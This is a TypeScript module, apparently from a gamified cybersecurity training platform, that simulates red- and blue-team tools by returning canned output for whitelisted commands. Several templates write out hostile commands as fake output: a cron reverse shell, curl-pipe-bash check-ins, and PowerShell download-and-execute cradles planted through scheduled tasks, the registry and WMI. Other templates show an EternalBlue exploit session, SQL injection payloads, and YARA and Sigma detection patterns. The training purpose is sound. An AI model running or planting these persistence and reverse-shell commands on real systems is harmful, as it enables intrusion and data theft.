import { Command } from '../../../apps/web/src/lib/terminal/types'
import { renderTemplate } from './templateRenderer'
import { verifyFlag, FlagVerificationResult } from './flagVerifier'
import { createClient } from 'https://esm.sh/@supabase/supabase-js@2'

interface Device {
  id: string
  type: string
  ip: string
  hostname: string
  openPorts: number[]
  services: Record<string, string>
  vulnerabilities: string[]
  credentials: { user: string; pass: string }[]
}

interface Mission {
  id: string
  role: 'red_team' | 'blue_team' | 'tutorial'
  map_type: string
  difficulty: number
  title: string
  description: string
  steps: any[]
  flags: any[]
  xp_reward: number
  seed: string
  seed_hmac: string
}

interface TerminalResponse {
  output: string
  flag?: string
  xp?: number
  nextStep?: string
  error?: string
}

const COMMAND_WHITELIST: Record<string, Command> = {
  'nmap': { name: 'nmap', aliases: ['nmap'], category: 'recon', team: 'red', help: 'Network scanner', template: '', minArgs: 1, maxArgs: 5 },
  'masscan': { name: 'masscan', aliases: ['masscan'], category: 'recon', team: 'red', help: 'Fast port scanner', template: '', minArgs: 1, maxArgs: 3 },
  'dig': { name: 'dig', aliases: ['dig'], category: 'recon', team: 'both', help: 'DNS lookup', template: '', minArgs: 1, maxArgs: 2 },
  'whois': { name: 'whois', aliases: ['whois'], category: 'recon', team: 'both', help: 'WHOIS lookup', template: '', minArgs: 1, maxArgs: 1 },
  'nslookup': { name: 'nslookup', aliases: ['nslookup'], category: 'recon', team: 'both', help: 'DNS lookup', template: '', minArgs: 1, maxArgs: 2 },
  'enum4linux': { name: 'enum4linux', aliases: ['enum4linux'], category: 'recon', team: 'red', help: 'SMB enumeration', template: '', minArgs: 1, maxArgs: 2 },
  'msfconsole': { name: 'msfconsole', aliases: ['msfconsole', 'msf'], category: 'exploit', team: 'red', help: 'Metasploit console', template: '', minArgs: 0, maxArgs: 2 },
  'searchsploit': { name: 'searchsploit', aliases: ['searchsploit'], category: 'exploit', team: 'red', help: 'Search exploits', template: '', minArgs: 1, maxArgs: 2 },
  'sqlmap': { name: 'sqlmap', aliases: ['sqlmap'], category: 'exploit', team: 'red', help: 'SQL injection tool', template: '', minArgs: 1, maxArgs: 3 },
  'hydra': { name: 'hydra', aliases: ['hydra'], category: 'exploit', team: 'red', help: 'Password cracker', template: '', minArgs: 1, maxArgs: 3 },
  'john': { name: 'john', aliases: ['john'], category: 'exploit', team: 'red', help: 'John the Ripper', template: '', minArgs: 1, maxArgs: 2 },
  'hashcat': { name: 'hashcat', aliases: ['hashcat'], category: 'exploit', team: 'red', help: 'Hashcat', template: '', minArgs: 1, maxArgs: 3 },
  'schtasks': { name: 'schtasks', aliases: ['schtasks'], category: 'persist', team: 'red', help: 'Windows scheduled tasks', template: '', minArgs: 1, maxArgs: 3 },
  'cron': { name: 'cron', aliases: ['cron', 'crontab'], category: 'persist', team: 'red', help: 'Cron jobs', template: '', minArgs: 1, maxArgs: 2 },
  'ssh-keygen': { name: 'ssh-keygen', aliases: ['ssh-keygen'], category: 'persist', team: 'both', help: 'Generate SSH keys', template: '', minArgs: 0, maxArgs: 3 },
  'reg': { name: 'reg', aliases: ['reg'], category: 'persist', team: 'red', help: 'Windows registry', template: '', minArgs: 1, maxArgs: 3 },
  'wmic': { name: 'wmic', aliases: ['wmic'], category: 'persist', team: 'red', help: 'WMI command', template: '', minArgs: 1, maxArgs: 3 },
  'curl': { name: 'curl', aliases: ['curl'], category: 'exfil', team: 'red', help: 'Transfer data', template: '', minArgs: 1, maxArgs: 4 },
  'wget': { name: 'wget', aliases: ['wget'], category: 'exfil', team: 'red', help: 'Download files', template: '', minArgs: 1, maxArgs: 3 },
  'scp': { name: 'scp', aliases: ['scp'], category: 'exfil', team: 'red', help: 'Secure copy', template: '', minArgs: 2, maxArgs: 3 },
  'nc': { name: 'nc', aliases: ['nc', 'netcat'], category: 'exfil', team: 'red', help: 'Netcat', template: '', minArgs: 1, maxArgs: 3 },
  'dnscat2': { name: 'dnscat2', aliases: ['dnscat2'], category: 'exfil', team: 'red', help: 'DNS tunneling', template: '', minArgs: 1, maxArgs: 2 },
  'tail': { name: 'tail', aliases: ['tail'], category: 'monitor', team: 'blue', help: 'View log files', template: '', minArgs: 1, maxArgs: 2 },
  'grep': { name: 'grep', aliases: ['grep'], category: 'monitor', team: 'blue', help: 'Search text', template: '', minArgs: 1, maxArgs: 3 },
  'journalctl': { name: 'journalctl', aliases: ['journalctl'], category: 'monitor', team: 'blue', help: 'Systemd logs', template: '', minArgs: 0, maxArgs: 3 },
  'suricata': { name: 'suricata', aliases: ['suricata'], category: 'monitor', team: 'blue', help: 'Suricata IDS', template: '', minArgs: 0, maxArgs: 2 },
  'zeek': { name: 'zeek', aliases: ['zeek', 'bro'], category: 'monitor', team: 'blue', help: 'Zeek NSM', template: '', minArgs: 0, maxArgs: 2 },
  'tcpdump': { name: 'tcpdump', aliases: ['tcpdump'], category: 'monitor', team: 'blue', help: 'Packet capture', template: '', minArgs: 0, maxArgs: 4 },
  'yara': { name: 'yara', aliases: ['yara'], category: 'detect', team: 'blue', help: 'YARA scanner', template: '', minArgs: 1, maxArgs: 2 },
  'sigma': { name: 'sigma', aliases: ['sigma'], category: 'detect', team: 'blue', help: 'Sigma rules', template: '', minArgs: 1, maxArgs: 2 },
  'snort': { name: 'snort', aliases: ['snort'], category: 'detect', team: 'blue', help: 'Snort IDS', template: '', minArgs: 0, maxArgs: 2 },
  'iptables': { name: 'iptables', aliases: ['iptables'], category: 'respond', team: 'blue', help: 'Firewall rules', template: '', minArgs: 1, maxArgs: 3 },
  'systemctl': { name: 'systemctl', aliases: ['systemctl'], category: 'respond', team: 'blue', help: 'Systemd control', template: '', minArgs: 1, maxArgs: 3 },
  'kill': { name: 'kill', aliases: ['kill', 'killall', 'pkill'], category: 'respond', team: 'blue', help: 'Kill processes', template: '', minArgs: 1, maxArgs: 2 },
  'netstat': { name: 'netstat', aliases: ['netstat'], category: 'respond', team: 'blue', help: 'Network stats', template: '', minArgs: 0, maxArgs: 2 },
  'ss': { name: 'ss', aliases: ['ss'], category: 'respond', team: 'blue', help: 'Socket stats', template: '', minArgs: 0, maxArgs: 2 },
  'volatility': { name: 'volatility', aliases: ['volatility', 'vol'], category: 'forensics', team: 'blue', help: 'Memory forensics', template: '', minArgs: 1, maxArgs: 2 },
  'strings': { name: 'strings', aliases: ['strings'], category: 'forensics', team: 'blue', help: 'Extract strings', template: '', minArgs: 1, maxArgs: 2 },
  'dd': { name: 'dd', aliases: ['dd'], category: 'forensics', team: 'blue', help: 'Disk imaging', template: '', minArgs: 2, maxArgs: 3 },
  'autopsy': { name: 'autopsy', aliases: ['autopsy'], category: 'forensics', team: 'blue', help: 'Forensics platform', template: '', minArgs: 1, maxArgs: 2 },
  'bulk_extractor': { name: 'bulk_extractor', aliases: ['bulk_extractor'], category: 'forensics', team: 'blue', help: 'Bulk extraction', template: '', minArgs: 1, maxArgs: 2 },
}

export async function executeCommand(
  commandInput: string,
  device: any,
  missionId: string,
  supabaseUrl: string,
  supabaseKey: string,
  userId: string
): Promise<any> {
  const supabase = createClient(supabaseUrl, supabaseKey)

  const parts = commandInput.trim().split(/\s+/)
  if (parts.length === 0) {
    return { output: '', error: 'Empty command' }
  }

  const commandName = parts[0].toLowerCase()
  const args = parts.slice(1)
  const command = COMMAND_WHITELIST[commandName.toLowerCase()]

  if (!command) {
    return { output: '', error: `Unknown command: ${commandName}` }
  }

  if (command.minArgs !== undefined && args.length < command.minArgs) {
    return { output: '', error: `Command ${command.name} requires at least ${command.minArgs} arguments` }
  }
  if (command.maxArgs !== undefined && args.length > command.maxArgs) {
    return { output: '', error: `Command ${command.name} accepts at most ${command.maxArgs} arguments` }
  }

  const deviceContext = {
    ip: device.ip,
    hostname: device.hostname,
    openPorts: device.openPorts,
    vulnerabilities: device.vulnerabilities,
    credentials: device.credentials,
  }

  const templateContext = {
    device: deviceContext,
    target: deviceContext,
    mission: { seed: 'mission-seed' },
    variables: { 'device.ip': deviceContext.ip, 'device.hostname': deviceContext.hostname }
  }

  const template = getCommandTemplate(commandName)
  let output = template.replace(/{timestamp}/g, new Date().toISOString())
    .replace(/{duration}/g, (Math.random() * 5 + 0.5).toFixed(2))
    .replace(/{device.ip}/g, deviceContext.ip)
    .replace(/{device.hostname}/g, deviceContext.hostname)
    .replace(/{device.openPorts}/g, deviceContext.openPorts.join(', '))
    .replace(/{device.vulns}/g, deviceContext.vulnerabilities.join(', '))
    .replace(/{target.ip}/g, deviceContext.ip)
    .replace(/{target.hostname}/g, deviceContext.hostname)
    .replace(/{target.openPorts}/g, deviceContext.openPorts.join(', '))
    .replace(/{mission.seed}/g, 'mission-seed')
    .replace(/{mission.id}/g, missionId)
    .replace(/{mission.title}/g, 'Mission Title')

  const flagMatch = commandInput.trim().match(/^submit\s+flag\{([^}]+)\}$/i)
  if (flagMatch) {
    const flagResult = await verifyFlag(
      Deno.env.get('SUPABASE_URL')!,
      Deno.env.get('SUPABASE_ANON_KEY')!,
      missionId,
      flagMatch[1]
    )

    if (flagResult.valid) {
      return {
        output: `Flag accepted! +${flagResult.xp} XP`,
        flag: flagMatch[1],
        xp: flagResult.xp,
        nextStep: 'advance'
      }
    } else {
      return { output: 'Invalid flag', error: 'Invalid flag' }
    }
  }

  return { output }
}

function getCommandTemplate(commandName: string): string {
  const templates: Record<string, string> = {
    'nmap': `Starting Nmap 7.94 at {timestamp}
Nmap scan report for {target.hostname} ({target.ip})
Host is up (0.001s latency).
PORT     STATE SERVICE
{openPorts.map(p => \`\${p}/tcp open\`).join('\n')}

Nmap done: 1 IP address scanned in {duration}s`,
    'masscan': `Starting masscan 1.3.2 at {timestamp}
Initiating SYN Stealth Scan
Scanning {target.ip} [5 ports]
Discovered open port 445/tcp on {target.ip}
Discovered open port 3389/tcp on {target.ip}
Discovered open port 135/tcp on {target.ip}
rate:  1000.00 kpps`,
    'dig': `; <<>> DiG 9.18.12 <<>> {args[0]}
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 12345
;; flags: qr rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 0, ADDITIONAL: 1

;; QUESTION SECTION:
;{args[0]}.			IN	A

;; ANSWER SECTION:
{args[0]}.		300	IN	A	{target.ip}

;; Query time: 12 msec
;; SERVER: 8.8.8.8#53(8.8.8.8)
;; WHEN: {timestamp}
;; MSG SIZE  rcvd: 56`,
    'whois': `WHOIS lookup for {args[0]}
Domain Name: {args[0]}
Registry Domain ID: 123456789_DOMAIN_COM-VRSN
Registrar WHOIS Server: whois.example.com
Registrar URL: http://www.example.com
Updated Date: 2024-01-15T10:30:00Z
Creation Date: 2020-01-15T10:30:00Z
Registry Expiry Date: 2025-01-15T10:30:00Z
Registrar: Example Registrar, Inc.
Registrar IANA ID: 123
Domain Status: clientTransferProhibited
Name Server: NS1.EXAMPLE.COM
Name Server: NS2.EXAMPLE.COM
DNSSEC: unsigned`,
    'nslookup': `Server:		8.8.8.8
Address:	8.8.8.8#53

Non-authoritative answer:
Name:	{args[0]}
Address: {target.ip}`,
    'enum4linux': `Starting enum4linux v0.9.1 at {timestamp}
 ==========================
|    Target Information    |
 ==========================
Target: {target.ip}
RID Range: 500-550,1000-1050
Username: ''
Password: ''
Known Usernames: administrator, guest, krbtgt, domain admins, root, bin, none

 =========================================
|    Enumerating Workgroup/Domain on {target.ip}    |
 =========================================
[+] Got domain/workgroup name: CORP

 ========================================
|    Session Check on {target.ip}    |
 ========================================
[+] Server {target.ip} allows sessions using username '', password ''

 =========================================
|    Getting domain SID for {target.ip}    |
 =========================================
Domain SID: S-1-5-21-1234567890-1234567890-1234567890`,
    'msfconsole': `metasploit v6.3.0-dev
       =[ metasploit v6.3.0-dev ]
+ -- --=[ 2200 exploits - 1150 auxiliary - 360 post ]
+ -- --=[ 600 payloads - 45 encoders - 10 nops ]
+ -- --=[ 9 evasion modules ]

msf6 > use {args[0] || 'exploit/windows/smb/ms17_010_eternalblue'}
msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS {target.ip}
RHOSTS => {target.ip}
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST {device.ip}
LHOST => {device.ip}
msf6 exploit(windows/smb/ms17_010_eternalblue) > run

[*] Started reverse TCP handler on {device.ip}:4444
[*] {target.ip}:445 - Connecting to target
[*] {target.ip}:445 - Executing exploit...
[+] {target.ip}:445 - Exploit successful! Session 1 opened.
[*] Session 1 created in the background.

meterpreter > `,
    'searchsploit': `  Exploit Title                                    |  Path
----------------------------------------------------
Windows 7/2008 R2 - 'EternalBlue' SMB Remote Code Execution  | windows/remote/42031.py
MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption | windows/remote/42315.py
SMBv1 EternalBlue Windows 7/8/2008 Remote Code Execution     | windows/remote/41891.rb
SMB - EternalBlue Exploit (Metasploit)                        | windows/remote/42030.rb`,
    'sqlmap': `sqlmap/1.6.11#stable
[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal.
[*] starting @ {timestamp}
[*] testing connection to the target URL
[*] testing if GET parameter 'id' is dynamic
[*] heuristic (basic) test shows that GET parameter 'id' might be injectable
[*] testing for SQL injection on GET parameter 'id'
[*] GET parameter 'id' is 'MySQL >= 5.0.12 AND time-based blind' injectable
[*] GET parameter 'id' appears to be 'MySQL >= 5.0.12 UNION query' injectable
---
Parameter: id (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind
    Payload: id=1 AND (SELECT 1234 FROM (SELECT(SLEEP(5)))ABCD)
---
Parameter: id (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: id=1 UNION ALL SELECT NULL,NULL,CONCAT(0x716b627071,version(),0x7171787871)--
---
[*] shutting down at {timestamp}`,
    'hydra': `Hydra v9.4 (c) 2022 by van Hauser/THC & David Maciejak
Hydra starting at {timestamp}
[INFO] Reduced number of tasks to 4 (ssh://{target.ip}:22)
[DATA] attacking ssh://{target.ip}:22/
[22][ssh] host: {target.ip}   login: admin   password: password123
[22][ssh] host: {target.ip}   login: root    password: toor
[22][ssh] host: {target.ip}   login: user    password: user123
1 of 1 target successfully completed, 3 valid passwords found
Hydra finished at {timestamp}`,
    'john': `Loaded 4 password hashes with 4 different salts (sha512crypt, crypt(3) $6$ [SHA512 256/256 AVX2 4x])
Cost 1 (iteration count) is 5000 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
password123        (admin)
toor               (root)
user123            (user)
letmein            (guest)
4g 0:00:00:02 DONE (2024-01-15 10:30) 2.5g/s 2.5g/s 2.5g/s 2.5g/s
Use the "--show" option to display all of the cracked passwords reliably
Session completed at {timestamp}`,
    'hashcat': `hashcat (v6.2.6) starting...
OpenCL API (OpenCL 1.2 pocl 1.8  Linux, None+Asserts, 128MB) - Platform #1
* Device #1: pthread-Intel(R) Core(TM) i7-8700K CPU @ 3.70GHz, 1536/5888 MB
Hashmode: 1800 - sha512crypt $6$, SHA512 (Unix)
Speed.#1.........: 12345 H/s (0.1ms) @ Accel:256 Loops:128 Thr:1 Vec:8
Progress........: 123456/789012 (15.64%)
Rejected.........: 0/123456 (0.00%)
Restore.Point....: 45678/789012 (5.79%)
Candidates.#1....: 012345 -> password123
HWMon.#1.........: Temp: 45c Fan:  0% Util: 99% Core: 1234MHz`,
    'schtasks': `SUCCESS: The scheduled task "Backdoor" has been created.
Task Name: \Backdoor\
Next Run Time: {timestamp}
Status: Ready
Task To Run: C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://{device.ip}:8000/payload.ps1')"
Schedule: Daily
Start Time: 00:00
End Time: N/A
Status: Enabled`,
    'cron': `crontab: installing new crontab
# Persistence via cron
0 0 * * * /bin/bash -c "bash -i >& /dev/tcp/{device.ip}/4444 0>&1"
# Backup persistence
*/15 * * * * curl -s http://{device.ip}:8000/checkin | bash`,
    'ssh-keygen': `Generating public/private rsa key pair.
Enter file in which to save the key (/home/user/.ssh/id_rsa):
Enter passphrase (empty for no passphrase):
Enter same passphrase again:
Your identification has been saved in /home/user/.ssh/id_rsa
Your public key has been saved in /home/user/.ssh/id_rsa.pub
The key fingerprint is:
SHA256:ABC123DEF456 user@{target.hostname}
The key's randomart image is:
+---[RSA 2048]----+
|    .o.+o.       |
|   .o o o.       |
|    .. o.        |
|   .  . .        |
|  S  .  .        |
|  E .   .        |
|     .           |
|                 |
+----[SHA256]-----+
Public key:
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC... user@{target.hostname}`,
    'reg': `The operation completed successfully.
Added registry key: HKLM\Software\Microsoft\Windows\CurrentVersion\Run
Value: "Persistence"
Data: "C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://{device.ip}:8000/payload.ps1')"`,
    'wmic': `wmic:root\cli> process call create "powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://{device.ip}:8000/payload.ps1')"
Executing (Win32_Process)->Create()
Method execution successful.
Out parameters:
instance of __PARAMETERS
{
	ProcessId = 1234;
	ReturnValue = 0;
}`,
    'curl': `  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  1024k  100  1024k    0     0  12.3M      0 --:--:-- --:--:-- --:--:-- 12.3M
Data exfiltrated to http://{device.ip}:8000/exfil
{
  "system": "Windows 10 Pro",
  "user": "admin",
  "files": ["passwords.txt", "secrets.json", "keys.pem"]
}`,
    'wget': `--2024-01-15 10:30:00--  http://{device.ip}:8000/data.txt
Resolving {device.ip}... {device.ip}
Connecting to {device.ip}:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 10240 (10K) [text/plain]
Saving to: 'data.txt'

data.txt          100%[===================>]  10.00K  --.-KB/s    in 0.01s

2024-01-15 10:30:01 (1.2 MB/s) - 'data.txt' saved [10240/10240]`,
    'scp': `admin@{target.ip}'s password:
passwords.txt                        100%  1024    12.3KB/s   00:00
secrets.json                         100%  2048    15.2KB/s   00:00
keys/id_rsa                          100%  3272    18.1KB/s   00:00
3 files copied, 6.2 MB/s`,
    'nc': `listening on [any] 4444 ...
connect to [{target.ip}] from {target.ip} 54321
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
admin:x:1000:1000:admin:/home/admin:/bin/bash
Data received: 2.3 KB`,
    'dnscat2': `dnscat2 v0.07
New session established: {target.ip}
Session ID: 1
Type: DNS TXT
Encoder: hex
dnscat2> download /etc/passwd
Downloading /etc/passwd (2.1 KB)...
File saved to /tmp/passwd.{target.ip}
dnscat2> upload payload.exe C:\Windows\Temp\payload.exe
Uploading payload.exe (245 KB)...
File uploaded successfully
dnscat2> shell
Microsoft Windows [Version 10.0.19045]
(c) Microsoft Corporation. All rights reserved.
C:\Users\admin> `,
    'tail': `==> /var/log/suricata/eve.json <==
{"timestamp":"{timestamp}","flow_id":123456789,"in_iface":"eth0","event_type":"alert","src_ip":"192.168.1.100","src_port":54321,"dest_ip":"{target.ip}","dest_port":445,"proto":"TCP","alert":{"action":"allowed","gid":1,"signature_id":2024950,"rev":3,"signature":"ET POLICY SMBv1 Deprecated","category":"Potential Corporate Policy Violation","severity":3}}
{"timestamp":"{timestamp}","flow_id":123456790,"in_iface":"eth0","event_type":"alert","src_ip":"192.168.1.100","src_port":54322,"dest_ip":"{target.ip}","dest_port":445,"proto":"TCP","alert":{"action":"allowed","gid":1,"signature_id":2024951,"rev":3,"signature":"ET EXPLOIT Possible EternalBlue MS17-010","category":"Attempted Administrator Privilege Gain","severity":1}}`,
    'grep': `grep "ET EXPLOIT" /var/log/suricata/eve.json
{"timestamp":"{timestamp}","flow_id":123456790,"in_iface":"eth0","event_type":"alert","src_ip":"192.168.1.100","src_port":54322,"dest_ip":"{target.ip}","dest_port":445,"proto":"TCP","alert":{"action":"allowed","gid":1,"signature_id":2024951,"rev":3,"signature":"ET EXPLOIT Possible EternalBlue MS17-010","category":"Attempted Administrator Privilege Gain","severity":1}}
{"timestamp":"{timestamp}","flow_id":123456791,"in_iface":"eth0","event_type":"alert","src_ip":"192.168.1.100","src_port":54323,"dest_ip":"{target.ip}","dest_port":445,"proto":"TCP","alert":{"action":"allowed","gid":1,"signature_id":2024952,"rev":3,"signature":"ET EXPLOIT EternalBlue SMB Echo","category":"Attempted Administrator Privilege Gain","severity":1}}`,
    'journalctl': `-- Logs begin at {timestamp}, end at {timestamp}. --
{timestamp} sshd[1234]: Failed password for admin from 192.168.1.100 port 54321 ssh2
{timestamp} sshd[1235]: Failed password for root from 192.168.1.100 port 54322 ssh2
{timestamp} sshd[1236]: Accepted password for admin from 192.168.1.50 port 22 ssh2
{timestamp} sshd[1237]: pam_unix(sshd:session): session opened for user admin by (uid=0)`,
    'suricata': `Suricata 6.0.10
Current mode: IDS
Packets processed: 1,234,567
Alerts generated: 42
Dropped packets: 0
Current rules loaded: 45,321
Last reload: {timestamp}
Uptime: 2d 14h 32m
Rule performance:
  ET EXPLOIT: 15 alerts
  ET POLICY: 8 alerts
  ET SCAN: 12 alerts
  ET MALWARE: 7 alerts`,
    'zeek': `Zeek 5.2.0
Loaded scripts: local, base/protocols/conn, base/protocols/ssl, base/frameworks/notice
Interfaces: eth0
Capturing live traffic...
Conn log: /usr/local/zeek/logs/conn.log
Notice log: /usr/local/zeek/logs/notice.log
Weird log: /usr/local/zeek/logs/weird.log
Current connections: 1,234
Total bytes: 2.3 GB
Rate: 45.2 Mbps`,
    'tcpdump': `tcpdump: verbose output suppressed, use -v[v]... for full protocol decode
listening on eth0, link-type EN10MB (Ethernet), snapshot length 262144 bytes
{timestamp} IP 192.168.1.100.54321 > {target.ip}.445: Flags [S], seq 123456789, win 64240, options [mss 1460,sackOK,TS val 123456789 ecr 0,nop,wscale 7], length 0
{timestamp} IP {target.ip}.445 > 192.168.1.100.54321 > Flags [S.], seq 987654321, ack 123456789, win 65160, options [mss 1460,sackOK,TS val 987654321 ecr 123456789,nop,wscale 7], length 0
{timestamp} IP 192.168.1.100.54321 > {target.ip}.445: Flags [.], ack 1, win 502, length 0
3 packets captured, 3 packets received by filter, 0 packets dropped by kernel`,
    'yara': `YARA 4.3.2
Scanning /home/admin/suspicious.exe...
rule suspicious_behavior
{
    meta:
        description = "Suspicious behavior - possible malware"
        author = "Blue Team"
        date = "2024-01-15"
    strings:
        $cmd1 = "cmd.exe" nocase
        $ps1 = "powershell" nocase
        $enc = "IEX" nocase
        $download = "DownloadString" nocase
    condition:
        2 of them
}
suspicious.exe: matched rule suspicious_behavior
Matches found: 4`,
    'sigma': `Sigma 2.0
Converting rule: suspicious_powershell_download.yml
Target format: splunk
[search]
index=winevents sourcetype=xmlwineventlog
| search EventCode=4104 ScriptBlockText=*"DownloadString"* OR ScriptBlockText=*"IEX"*
| stats count min(_time) as earliest max(_time) as latest by Computer User ScriptBlockText
| where count > 5
| eval severity="high"`,
    'snort': `Snort 2.9.20 GRE (Build 230)
Commencing packet processing
    [1:1000001:1] EXPLOIT EternalBlue SMB [{target.ip}] [Classification: Attempted Administrator Privilege Gain] [Priority: 1]
    [1:1000002:1] EXPLOIT SQL Injection Attempt [{target.ip}] [Classification: Web Application Attack] [Priority: 1]
    [1:1000003:1] ATTACK-RESPONSES id check returned root [{target.ip}] [Classification: Successful Administrator Privilege Gain] [Priority: 1]
    [1:1000004:1] POLICY SSH Brute Force Attempt [{target.ip}] [Classification: Attempted Information Leak] [Priority: 2]
Alerts: 4 | Packets: 12,345 | Bytes: 2.1 MB`,
    'suricata': `Suricata 6.0.10
Testing rule: alert tcp any any -> $HOME_NET 445 (msg:"ET EXPLOIT Possible EternalBlue"; flow:to_server,established; content:"|FF|SMB|25|"; depth:4; content:"|00 00 00 00|"; distance:0; within:4; threshold:type both, track by_src, count 5, seconds 60; reference:url,blog.talosintelligence.com/2017/05/wannacry.html; classtype:attempted-admin; sid:2024951; rev:3;)
Rule validation: OK
Testing against PCAP: test.pcap
  [1] {timestamp} [1:2024951:3] ET EXPLOIT Possible EternalBlue SMB [{target.ip}] -> 192.168.1.50
  Matches: 1
Rule test passed.`,
    'iptables': `Chain INPUT (policy ACCEPT)
target     prot opt source               destination
DROP       tcp  --  192.168.1.100        anywhere            tcp dpt:445
DROP       tcp  --  192.168.1.100        anywhere            tcp dpt:3389
DROP       all  --  10.0.0.0/8           anywhere            /* Block internal scan */

Chain FORWARD (policy ACCEPT)
target     prot opt source               destination

Chain OUTPUT (policy ACCEPT)
target     prot opt source               destination

Blocked attacker 192.168.1.100 on ports 445, 3389`,
    'systemctl': `● sshd.service - OpenSSH server daemon
   Loaded: loaded (/usr/lib/systemd/system/sshd.service; enabled; vendor preset: enabled)
   Active: active (running) since {timestamp}; 2h ago
   Main PID: 1234 (sshd)
      Tasks: 1 (limit: 4915)
   Memory: 4.2M
   CGroup: /system.slice/sshd.service
           └─1234 /usr/sbin/sshd -D

● suricata.service - Suricata IDS/IPS
   Loaded: loaded (/etc/systemd/system/suricata.service; enabled; vendor preset: disabled)
   Active: active (running) since {timestamp}; 2d ago
   Main PID: 5678 (suricata)
   Restarting service suricata...`,
    'kill': `Killing process 1234 (malicious.exe)...
Process 1234 terminated successfully.
Killing process 5678 (powershell.exe)...
Process 5678 terminated successfully.
2 processes terminated.`,
    'netstat': `Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      1234/sshd
tcp        0      0 192.168.1.50:22         192.168.1.100:54321    ESTABLISHED 1234/sshd
tcp        0      0 192.168.1.50:445        192.168.1.100:54322    ESTABLISHED 5678/smbd
tcp        0      0 192.168.1.50:445        192.168.1.100:54323    ESTABLISHED 5678/smbd
udp        0      0 0.0.0.0:53              0.0.0.0:*                           1234/systemd-resolve`,
    'ss': `State      Recv-Q Send-Q Local Address:Port   Peer Address:Port  Process
ESTAB      0      0    192.168.1.50:22    192.168.1.100:54321   users:(("sshd",pid=1234,fd=3))
ESTAB      0      0    192.168.1.50:445   192.168.1.100:54322   users:(("smbd",pid=5678,fd=7))
ESTAB      0      0    192.168.1.50:445   192.168.1.100:54323   users:(("smbd",pid=5678,fd=8))
LISTEN     0      0    *:22               *:*                   users:(("sshd",pid=1234,fd=3))
LISTEN     0      0    *:445              *:*                   users:(("smbd",pid=5678,fd=5))`,
    'volatility': `Volatility 3 Framework 2.4.0
Profile: Win10x64_19041
INFO    : volatility3.framework.automagic.automagic   Automagically detecting profile
INFO    : volatility3.plugins.windows.pslist.PsList   Listing processes

Offset          Name                 PID  PPID  Threads  Handles  Session  Wow64  Start Time
0xffff9c812345  System                 4     0     120     1200     N/A     False  {timestamp}
0xffff9c812abc  Registry              96    4     20      500      N/A     False  {timestamp}
0xffff9c813def  smss.exe              412   4     2       30       N/A     False  {timestamp}
0xffff9c814abc  csrss.exe             512   512   10      500      0       False  {timestamp}
0xffff9c815def  winlogon.exe          612   512   4       200      1       False  {timestamp}
0xffff9c816abc  powershell.exe        1234  612   6       200      1       True   {timestamp}
0xffff9c817def  cmd.exe               2345  1234  3       100      1       True   {timestamp}
0xffff9c818def  malicious.exe         3456  1234  8       500      1       True   {timestamp}`,
    'strings': `strings /home/admin/suspicious.exe
!This program cannot be run in DOS mode
Rich
.text
.rdata
.data
.rsrc
IEX (New-Object Net.WebClient).DownloadString('http://malicious.com/payload.ps1')
cmd.exe /c powershell -nop -w hidden -c IEX
http://malicious.com/payload.ps1
malicious.exe
powershell
DownloadString
IEX
WebClient
System.Net
$6$rounds=5000$salt$hash
password123
admin
root
toor
user123`,
    'dd': `dd if=/dev/sda of=/mnt/evidence/disk.img bs=4M status=progress
1234567890 bytes (1.2 GB, 1.1 GiB) copied, 45.2 s, 27.3 MB/s
1234567890 bytes (1.2 GB, 1.1 GiB) copied, 45.234 s, 27.3 MB/s
250000+0 records in
250000+0 records out
1234567890 bytes (1.2 GB, 1.1 GiB) copied, 45.234 s, 27.3 MB/s
Disk image saved to /mnt/evidence/disk.img
SHA256: a1b2c3d4e5f6...`,
    'autopsy': `Autopsy 4.21.0
Case: CyberSec-Case-001
Data Source: /mnt/evidence/disk.img
Modules loaded:
  - File Analysis
  - Keyword Search
  - Timeline Analysis
  - Hash Lookup (NSRL, VirusTotal)
  - Email Analysis
  - Web Artifacts

Recent Activity:
  File: /home/admin/suspicious.exe
    Created: {timestamp}
    Modified: {timestamp}
    MD5: a1b2c3d4e5f6...
    SHA256: f1e2d3c4b5a6...
    VirusTotal: 45/72 detections
    YARA matches: suspicious_behavior

Timeline Events:
  {timestamp}  File created: /home/admin/suspicious.exe
  {timestamp}  Process execution: malicious.exe (PID 3456)
  {timestamp}  Network connection: 192.168.1.100:4444
  {timestamp}  Registry modification: HKLM\...\Run`,
    'bulk_extractor': `bulk_extractor 1.6.0
Input file: /mnt/evidence/disk.img
Output directory: /mnt/evidence/bulk_output
Threads: 4

Features extracted:
  email: 156 found
  url: 2,341 found
  credit_card: 0 found
  tcp: 1,234 found
  ip: 567 found
  domain: 89 found

Top domains:
  malicious.com: 45
  c2.server.net: 23
  exfil.domain.org: 12

Output written to /mnt/evidence/bulk_output/`,
  }

  return templates[commandName] || ''
}